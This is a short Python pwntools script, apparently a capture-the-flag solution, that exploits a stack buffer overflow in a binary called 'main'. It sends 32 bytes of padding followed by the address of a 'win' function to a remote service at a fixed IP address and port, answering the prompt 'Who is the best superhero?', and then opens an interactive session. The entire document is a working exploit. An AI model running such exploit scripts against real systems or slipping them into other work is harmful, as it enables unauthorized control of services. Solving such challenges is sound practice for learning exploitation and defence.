#!/usr/bin/env python3
from pwn import *

# context.log_level = "debug"

HOST = "136.115.87.65"
PORT = 31778

exe = "./main"
win = 0x4011f6

payload = b"A" * 32 + p64(win)

# Local test:
# io = process(exe)

# Remote:
io = remote(HOST, PORT)

io.sendlineafter(b"Who is the best superhero? ", payload)

io.interactive()